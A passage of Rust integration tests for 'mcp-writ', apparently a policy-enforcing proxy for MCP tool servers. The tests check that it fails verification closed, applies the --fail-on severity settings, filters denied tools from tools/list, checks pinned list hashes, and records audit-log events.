    let msg = error_message(&next);
    assert!(
        msg.contains("tools/list verification failed"),
        "expected stable refusal text, got: {msg}"
    );
    assert!(
        !next.contains("CC-001"),
        "verification detail must not reach the client: {next}"
    );

    drop(stdin);
}

#[tokio::test]
async fn list_changed_relist_error_keeps_tools_call_denied() {
    let dir = make_test_dir("list_changed_error");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv_list_changed_on_ping("list_changed_error"),
        &[],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    // The initialize-time verification probe consumes the clean first
    // list; the ping makes the fixture emit list_changed, and the guard's
    // internal relist is answered (after 400ms) with a JSON-RPC error —
    // the session must abort without forwarding the notification or ever
    // letting a call reach the child (which would answer {"ok":true}).
    // Once the ping answer is back the gate is raised, so the call lands
    // in the relist window deterministically; then drain to EOF.
    trigger_list_changed(&mut stdin, &mut reader, 90).await;
    let mid = r#"{"jsonrpc":"2.0","id":91,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt"}}}"#;
    let _ = stdin.write_all(format!("{mid}\n").as_bytes()).await;
    let _ = stdin.flush().await;

    let drained = timeout(Duration::from_secs(TIMEOUT_SECS), async {
        let mut forwarded = Vec::new();
        while let Some(line) = reader
            .next_line()
            .await
            .expect("IO error reading mcp-writ stdout")
        {
            if line.starts_with("{\"jsonrpc\"") {
                forwarded.push(line);
            }
        }
        forwarded
    })
    .await
    .expect("session must abort (stdout EOF) after relist error");

    assert!(
        drained
            .iter()
            .all(|l| json_method(l).as_deref() != Some("notifications/tools/list_changed")),
        "must not forward list_changed after relist error: {drained:?}"
    );
    assert!(
        drained.iter().all(|l| !l.contains("\"ok\":true")),
        "must not reach the child after relist error: {drained:?}"
    );

    drop(stdin);
}

// ─── P2: inspect -c / --eval ────────────────────────────────────────

#[test]
fn inspect_inline_eval_warns_and_skips_ast_and_elf() {
    let mut cmd = std::process::Command::new(env!("CARGO_BIN_EXE_mcp-writ"));
    cmd.arg("inspect").arg("--");
    if cfg!(windows) {
        cmd.args(["py", "-3", "-c", "print(1)"]);
    } else {
        cmd.args(["python3", "-c", "print(1)"]);
    }
    let output = cmd.output().expect("spawn inspect");
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        output.status.success(),
        "inspect -c should exit 0, status={:?} stderr={stderr}",
        output.status
    );
    assert!(
        stderr.contains("not statically parseable")
            && stderr.contains("skipping source AST and native binary"),
        "expected InlineEval warning, stderr={stderr}"
    );
}

// ─── P2: generate-policy --self-test CLI ────────────────────────────

#[test]
fn generate_policy_self_test_cli_runs() {
    let script = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("tests/fixtures/py_mcp/eval_only.py");
    let mut cmd = std::process::Command::new(env!("CARGO_BIN_EXE_mcp-writ"));
    cmd.args(["generate-policy", "--self-test", "--"]);
    if cfg!(windows) {
        cmd.args(["py", "-3"]);
    } else {
        cmd.arg("python3");
    }
    cmd.arg(script);
    cmd.env("MCP_WRIT_SKIP_SANDBOX", "1");
    let output = cmd.output().expect("spawn generate-policy --self-test");
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stdout.contains("policy version=") || stdout.contains("policy version"),
        "draft should be printed, stdout={stdout} stderr={stderr}"
    );
    assert!(
        stderr.contains("auditor:"),
        "self-test path must print auditor: line, stderr={stderr}"
    );
    let code = output.status.code().unwrap_or(1);
    assert!(
        code == 0 || code == 2,
        "self-test should complete (0=evidence, 2=insufficient), got {code}: stderr={stderr}"
    );
}

// ─── F7-D1: --fail-on severity dial ─────────────────────────────────

async fn tools_list_response(
    fail_on: Option<&str>,
    extra_env: &[(&str, &str)],
    fixture: &str,
    dry_run: bool,
) -> (String, String) {
    let dir = make_test_dir(&format!("fail_on_{fixture}"));
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut env = extra_env.to_vec();
    env.push(("MCP_WRIT_FIXTURE", fixture));
    let mut child = spawn_guard_with(&policy, dry_run, fail_on, &scripted_argv(), &env);
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let stderr = child.stderr.take().expect("stderr");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    let request = r#"{"jsonrpc":"2.0","id":40,"method":"tools/list","params":{}}"#;
    let response = send_and_recv(&mut stdin, &mut reader, request).await;
    drop(stdin);
    let mut stderr_lines = BufReader::new(stderr).lines();
    let mut stderr_text = String::new();
    let _ = timeout(Duration::from_millis(500), async {
        while let Ok(Some(line)) = stderr_lines.next_line().await {
            stderr_text.push_str(&line);
            stderr_text.push('\n');
        }
    })
    .await;
    (response, stderr_text)
}

#[tokio::test]
async fn fail_on_default_high_still_aborts_cc005() {
    let (response, _) = tools_list_response(None, &[], "tools_list_cc005", false).await;
    assert!(json_has_error(&response), "got: {response}");
    assert!(!json_has_result(&response), "got: {response}");
    assert!(
        error_message(&response).contains("tools/list verification failed"),
        "got: {response}"
    );
    assert!(
        !response.contains("CC-005"),
        "verification detail must not reach the client: {response}"
    );
}

#[tokio::test]
async fn fail_on_critical_demotes_high_cc005_and_still_aborts_cc001() {
    let (high, _) = tools_list_response(Some("critical"), &[], "tools_list_cc005", false).await;
    assert!(
        json_has_result(&high),
        "fail-on critical must forward High CC-005: {high}"
    );
    assert!(!json_has_error(&high), "got: {high}");

    let (crit, _) = tools_list_response(Some("critical"), &[], "tools_list_cc001", false).await;
    assert!(json_has_error(&crit), "CC-001 must still abort: {crit}");
    assert!(!json_has_result(&crit), "got: {crit}");
}

#[tokio::test]
async fn fail_on_none_never_aborts_on_cc_and_warns_stderr() {
    let (response, stderr) =
        tools_list_response(Some("none"), &[], "tools_list_cc001", false).await;
    assert!(
        json_has_result(&response),
        "fail-on none must not abort on CC-001: {response}"
    );
    assert!(!json_has_error(&response), "got: {response}");
    assert!(
        stderr.contains("never aborts on CC") && stderr.contains("dangerous"),
        "startup must warn on stderr, got: {stderr}"
    );
}

#[tokio::test]
async fn fail_on_env_critical_without_cli() {
    let (response, _) = tools_list_response(
        None,
        &[("MCP_WRIT_FAIL_ON", "critical")],
        "tools_list_cc005",
        false,
    )
    .await;
    assert!(
        json_has_result(&response),
        "env fail-on critical must forward High: {response}"
    );
}

#[tokio::test]
async fn fail_on_cli_overrides_env() {
    let (response, _) = tools_list_response(
        Some("high"),
        &[("MCP_WRIT_FAIL_ON", "none")],
        "tools_list_cc005",
        false,
    )
    .await;
    assert!(
        json_has_error(&response),
        "CLI high must win over env none: {response}"
    );
}

#[tokio::test]
async fn fail_on_empty_env_is_default_high() {
    let (response, _) =
        tools_list_response(None, &[("MCP_WRIT_FAIL_ON", "")], "tools_list_cc005", false).await;
    assert!(
        json_has_error(&response),
        "empty env must default to high: {response}"
    );
}

#[tokio::test]
async fn fail_on_dry_run_uses_same_threshold() {
    let (blocked, _) = tools_list_response(Some("high"), &[], "tools_list_cc005", true).await;
    assert!(
        json_has_error(&blocked),
        "dry-run + high still aborts High: {blocked}"
    );

    let (forwarded, _) = tools_list_response(Some("critical"), &[], "tools_list_cc005", true).await;
    assert!(
        json_has_result(&forwarded),
        "dry-run + critical must use the same High demotion: {forwarded}"
    );
}

#[tokio::test]
async fn fail_on_critical_list_changed_high_is_forwarded() {
    let dir = make_test_dir("fail_on_list_changed_cc005");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard_with(
        &policy,
        false,
        Some("critical"),
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "list_changed_cc005")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let list = r#"{"jsonrpc":"2.0","id":80,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(json_has_result(&list_resp), "got: {list_resp}");

    let notif = timeout(Duration::from_secs(TIMEOUT_SECS), async {
        loop {
            let line = reader
                .next_line()
                .await
                .expect("IO error reading mcp-writ stdout")
                .expect("unexpected EOF waiting for list_changed");
            if line.starts_with("{\"jsonrpc\"") {
                return line;
            }
        }
    })
    .await
    .expect("timeout waiting for forwarded list_changed");
    assert_eq!(
        json_method(&notif).as_deref(),
        Some("notifications/tools/list_changed"),
        "High relist under fail-on critical must forward: {notif}"
    );

    drop(stdin);
}

#[test]
fn fail_on_invalid_cli_and_env_reject_at_startup() {
    let output = std::process::Command::new(env!("CARGO_BIN_EXE_mcp-writ"))
        .args(["run", "--fail-on", "medium", "--", "true"])
        .output()
        .expect("spawn");
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("medium"), "got: {stderr}");
    assert!(stderr.contains("high, critical, or none"), "got: {stderr}");

    let output = std::process::Command::new(env!("CARGO_BIN_EXE_mcp-writ"))
        .args(["run", "--", "true"])
        .env("MCP_WRIT_FAIL_ON", "medium")
        .output()
        .expect("spawn");
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("medium"), "got: {stderr}");

    let output = std::process::Command::new(env!("CARGO_BIN_EXE_mcp-writ"))
        .args(["run", "--no-fail", "--", "true"])
        .output()
        .expect("spawn");
    assert!(!output.status.success(), "--no-fail must not exist");
}

// ─── tools/list allowlist filter ────────────────────────────────────

/// One allowed tool (`read_file`), one denied (`fetch_url`), one unlisted
/// (`fail_write`). The `tools_call_ok` fixture — and `list_changed_ok`
/// relists — advertise all three.
const FILTER_POLICY: &str = r##"
policy version=1
defaults {
    filesystem {
        secret-overlay #true
    }
    environment {
        allow "MCP_WRIT_FIXTURE"
    }
}
logging level="info" fail_closed=#false
server "tool-enforcement" {
    tool "read_file" side_effect="read_only" {
        filesystem {
            allow "/workspace/**"
        }
    }
    tool "fetch_url" deny=#true
}
"##;

/// Insert a `tools-list-hash` pin into [`FILTER_POLICY`]'s server block.
fn filter_policy_with_hash(hash: &str) -> String {
    FILTER_POLICY.replacen(
        "server \"tool-enforcement\" {",
        &format!("server \"tool-enforcement\" {{\n    tools-list-hash \"{hash}\""),
        1,
    )
}

/// Names in `result.tools` of a tools/list response line.
fn json_tool_names(response: &str) -> Vec<String> {
    let json = nojson::RawJson::parse(response).expect("valid JSON");
    let Some(tools) = json
        .value()
        .to_member("result")
        .ok()
        .and_then(|m| m.optional())
        .and_then(|r| r.to_member("tools").ok().and_then(|m| m.optional()))
    else {
        return Vec::new();
    };
    let mut names = Vec::new();
    if let Ok(items) = tools.to_array() {
        for item in items {
            if let Some(name) = item
                .to_member("name")
                .ok()
                .and_then(|m| m.optional())
                .and_then(|v| v.to_unquoted_string_str().ok())
            {
                names.push(name.into_owned());
            }
        }
    }
    names
}

/// Reap the guard after stdin EOF: a child that outlives the pipe is a
/// hang, not a usable audit target — kill it and fail rather than read
/// a log it may still hold open.
async fn wait_for_guard_exit(guard: &mut ChildGuard) {
    if timeout(Duration::from_secs(TIMEOUT_SECS), guard.0.wait())
        .await
        .is_err()
    {
        let _ = guard.0.kill().await;
        panic!("mcp-writ did not exit after stdin EOF");
    }
}

/// Lines in `audit` whose `"event_type"` field is `event_type`.
fn audit_events<'a>(audit: &'a str, event_type: &str) -> Vec<&'a str> {
    audit
        .lines()
        .filter(|l| l.contains(&format!("\"event_type\":\"{event_type}\"")))
        .collect()
}

/// Query the scripted fixture directly for its advertised tools/list so a
/// pinned hash is computed on the real response, not a retyped copy.
async fn advertised_tools(fixture: &str) -> Vec<mcp_writ::tool_def::ToolDefinition> {
    let argv = scripted_argv();
    let mut server = Command::new(&argv[0])
        .args(&argv[1..])
        .env("MCP_WRIT_FIXTURE", fixture)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .expect("failed to spawn scripted fixture");
    let mut stdin = server.stdin.take().expect("stdin");
    let stdout = server.stdout.take().expect("stdout");
    // Guard so a handshake/read panic still kills the fixture process.
    let mut server = ChildGuard(server);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let list = r#"{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}"#;
    let line = send_and_recv(&mut stdin, &mut reader, list).await;
    drop(stdin);
    let _ = server.0.kill().await;
    mcp_writ::protocol::tools_list::parse_tools_list_response(&line)
        .expect("fixture tools/list must parse")
}

#[tokio::test]
async fn tools_list_hides_denied_and_unlisted_tools() {
    let dir = make_test_dir("list_filter");
    let policy = write_policy(dir.path(), FILTER_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let list = r#"{"jsonrpc":"2.0","id":40,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(json_has_result(&list_resp), "got: {list_resp}");
    assert!(!json_has_error(&list_resp), "got: {list_resp}");
    assert_eq!(
        json_tool_names(&list_resp),
        vec!["read_file"],
        "only the allowed tool may reach the client: {list_resp}"
    );
    assert!(
        !list_resp.contains("fetch_url") && !list_resp.contains("fail_write"),
        "denied and unlisted tool names must not appear: {list_resp}"
    );

    drop(stdin);
}

#[tokio::test]
async fn tools_list_dry_run_keeps_all_tools_and_observes() {
    let dir = make_test_dir("list_filter_dry");
    let policy = write_policy(dir.path(), FILTER_POLICY);
    let audit_log = common::next_audit_log_path();
    let mut child = spawn_guard_at(
        &policy,
        true,
        None,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
        &audit_log,
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let mut guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let list = r#"{"jsonrpc":"2.0","id":41,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(json_has_result(&list_resp), "got: {list_resp}");
    let mut names = json_tool_names(&list_resp);
    names.sort();
    assert_eq!(
        names,
        vec!["fail_write", "fetch_url", "read_file"],
        "dry-run must forward the full advertised set: {list_resp}"
    );

    // The audit log must still record what a normal run would have hidden.
    drop(stdin);
    wait_for_guard_exit(&mut guard).await;
    let audit = std::fs::read_to_string(&audit_log).expect("read audit log");
    let filtered = audit_events(&audit, "tools_list.filtered");
    // The initialize-time verification probe runs its own filtered
    // listing, and a client list answered from the probe's verified copy
    // may not re-emit — so the count is 1 or 2 depending on the race.
    assert!(
        !filtered.is_empty(),
        "expected at least one tools_list.filtered event: {audit}"
    );
    assert!(
        filtered[0].contains("\"action\":\"observed\""),
        "dry-run filter event must be observed: {}",
        filtered[0]
    );
    // The full advertised list was delivered: the would-be denial is an
    // `observed` action on a completed operation — `outcome` is `success`.
    assert!(
        filtered[0].contains("\"outcome\":\"success\""),
        "dry-run filter event must be a success: {}",
        filtered[0]
    );
    assert!(
        filtered[0].contains("fetch_url") && filtered[0].contains("fail_write"),
        "hidden tool names must be enumerated: {}",
        filtered[0]
    );
}

#[tokio::test]
async fn tools_list_hash_pins_full_advertised_set_not_filtered_view() {
    let advertised = advertised_tools("tools_call_ok").await;
    let full_hash =
        mcp_writ::verifier::tools_diff::hash_tools_list(&advertised).expect("hash advertised set");
    let filtered_hash = mcp_writ::verifier::tools_diff::hash_tools_list(
        &advertised
            .iter()
            .filter(|t| t.name == "read_file")
            .cloned()
            .collect::<Vec<_>>(),
    )
    .expect("hash filtered view");
    assert_ne!(
        full_hash, filtered_hash,
        "advertised set and filtered view must hash differently"
    );

    // Pin on the full advertised set: verification passes and the client
    // still receives only the allowed tool.
    let dir = make_test_dir("list_pin_full");
    let policy = write_policy(dir.path(), &filter_policy_with_hash(&full_hash));
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let first_guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let list = r#"{"jsonrpc":"2.0","id":42,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(json_has_result(&list_resp), "got: {list_resp}");
    assert_eq!(
        json_tool_names(&list_resp),
        vec!["read_file"],
        "pinned view must still be filtered: {list_resp}"
    );
    drop(stdin);
    drop(first_guard);

    // Pin on the filtered one-tool view instead: the advertised set no
    // longer matches, so verification must fail closed.
    let bad_dir = make_test_dir("list_pin_filtered");
    let bad_policy = write_policy(bad_dir.path(), &filter_policy_with_hash(&filtered_hash));
    let bad_audit = common::next_audit_log_path();
    let mut child = spawn_guard_at(
        &bad_policy,
        false,
        None,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
        &bad_audit,
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let mut guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let list = r#"{"jsonrpc":"2.0","id":43,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(
        json_has_error(&list_resp),
        "filtered-view pin must fail verification: {list_resp}"
    );
    assert!(!json_has_result(&list_resp), "got: {list_resp}");
    drop(stdin);
    wait_for_guard_exit(&mut guard).await;
    // The paired outcome: a blocked verification is a genuine failure —
    // `tools_list.verified` commits `outcome=failure`/`action=observed`
    // with `blocked=true`, unlike the delivered filter's `success`.
    let audit_text = std::fs::read_to_string(&bad_audit).expect("read audit log");
    let verified = audit_events(&audit_text, "tools_list.verified")
        .first()
        .copied()
        .unwrap_or_else(|| panic!("blocked listing must commit tools_list.verified: {audit_text}"));
    assert!(
        verified.contains("\"outcome\":\"failure\"")
            && verified.contains("\"action\":\"observed\"")
            && verified.contains("blocked=true"),
        "blocked verification must record failure/observed: {verified}"
    );
}

#[tokio::test]
async fn list_changed_relist_is_filtered() {
    let dir = make_test_dir("list_changed_filter");
    let policy = write_policy(dir.path(), FILTER_POLICY);
    let audit_log = common::next_audit_log_path();
    let mut child = spawn_guard_at(
        &policy,
        false,
        None,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "list_changed_ok")],
        &audit_log,
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let mut guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    // First list advertises only read_file.
    let list = r#"{"jsonrpc":"2.0","id":70,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(json_has_result(&list_resp), "got: {list_resp}");
    assert_eq!(
        json_tool_names(&list_resp),
        vec!["read_file"],
        "got: {list_resp}"
    );

    // The fixture then emits list_changed; the guard re-lists internally
    // (the relist advertises the full three-tool set), revalidates, and
    // forwards the held notification.
    let notif = timeout(Duration::from_secs(TIMEOUT_SECS), async {
        loop {
            let line = reader
                .next_line()
                .await
                .expect("IO error reading mcp-writ stdout")
                .expect("unexpected EOF waiting for list_changed");
            if line.starts_with("{\"jsonrpc\"") {
                return line;
            }
        }
    })
    .await
    .expect("timeout waiting for forwarded list_changed");
    assert_eq!(
        json_method(&notif).as_deref(),
        Some("notifications/tools/list_changed"),
        "notification must be forwarded after revalidation: {notif}"
    );

    // The list transferred after revalidation is filtered the same way:
    // three tools were advertised, only read_file reaches the client.
    let relist = r#"{"jsonrpc":"2.0","id":71,"method":"tools/list","params":{}}"#;
    let relist_resp = send_and_recv(&mut stdin, &mut reader, relist).await;
    assert!(json_has_result(&relist_resp), "got: {relist_resp}");
    assert_eq!(
        json_tool_names(&relist_resp),
        vec!["read_file"],
        "the post-revalidation list must be filtered too: {relist_resp}"
    );
    assert!(
        !relist_resp.contains("fetch_url") && !relist_resp.contains("fail_write"),
        "got: {relist_resp}"
    );

    // The audit log records the filtering the client never sees: the
    // relist advertised the full three-tool set, so its `tools_list.filtered`
    // event enumerates the hidden pair. The first (clean, single-tool) list
    // hid nothing, so every filtered event here came from the relist path.
    drop(stdin);
    wait_for_guard_exit(&mut guard).await;
    let audit = std::fs::read_to_string(&audit_log).expect("read audit log");
    let filtered = audit_events(&audit, "tools_list.filtered");
    assert!(
        !filtered.is_empty(),
        "the relist path must emit a tools_list.filtered event: {audit}"
    );
    assert!(
        filtered
            .iter()
            .all(|e| e.contains("fetch_url") && e.contains("fail_write")),
        "filtered events must enumerate the relist's hidden tools: {filtered:?}"
    );
    assert!(
        filtered
            .iter()
            .all(|e| e.contains("\"outcome\":\"success\"")),
        "filtered events deliver the filtered list — outcome is success: {filtered:?}"
    );
}

#[tokio::test]
async fn tools_list_empty_when_policy_has_no_tools() {
    let dir = make_test_dir("list_empty");
    let policy = write_policy(
        dir.path(),
        "policy version=1\nlogging level=\"info\" fail_closed=#false\n",
    );
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    // A policy with no tool entries is a normal filtered-empty result, not
    // an error.
    let list = r#"{"jsonrpc":"2.0","id":44,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(json_has_result(&list_resp), "got: {list_resp}");
    assert!(!json_has_error(&list_resp), "got: {list_resp}");
    assert!(
        list_resp.contains("\"tools\":[]"),
        "expected an empty tools array: {list_resp}"
    );

    drop(stdin);
}
